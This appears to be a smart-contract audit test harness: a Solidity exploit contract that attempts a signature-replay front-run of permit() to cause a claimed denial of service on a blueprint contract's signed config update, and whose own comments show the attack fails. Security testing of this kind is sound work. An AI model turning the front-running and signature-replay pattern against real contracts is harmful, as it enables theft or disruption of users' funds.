// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9111_L07_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);

        // Admin sets up payment token and costs
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        // Worker setup
        uint256 pk = 0xA11CE;
        address worker = vm.addr(pk);
        mockToken.mint(worker, 1000e18);
        vm.prank(worker);
        mockToken.approve(address(blueprint), 1000e18);

        // Worker creates agent with token -> deploymentOwners[reqId] = worker
        bytes32 projectId = bytes32(uint256(1));
        vm.prank(worker);
        bytes32 reqId = blueprint.createAgentWithToken(
            projectId, "proposal", worker, "server", address(mockToken)
        );

        // Worker signs update authorization
        string memory config = "updated";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, config, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        address attacker = address(0xCAFE);
        address relayer = address(0xDEAD);
        _victim(relayer);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Attacker attempts to front-run permit() with copied signature.
        // MockERC20 has no permit(), so this reverts (low-level call returns false).
        vm.prank(attacker);
        (bool permitOk,) = address(mockToken).call(
            abi.encodeWithSignature(
                "permit(address,address,uint256,uint256,uint8,bytes32,bytes32)",
                worker, address(blueprint), 1000e18, block.timestamp + 100, v, r, s
            )
        );
        // permitOk is false; the protocol never calls permit anyway.

        // Relayer submits the WithSig update. Protocol uses transferFrom (allowance),
        // not permit, so the update succeeds despite the attacker's attempt.
        vm.prank(relayer);
        (bool success,) = address(blueprint).call(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
                address(mockToken), projectId, reqId, config, sig
            )
        );

        // Claimed DoS: relayer tx should revert. It does not, so this assertion fails.
        assertFalse(success, "DoS did not occur");
    }
}
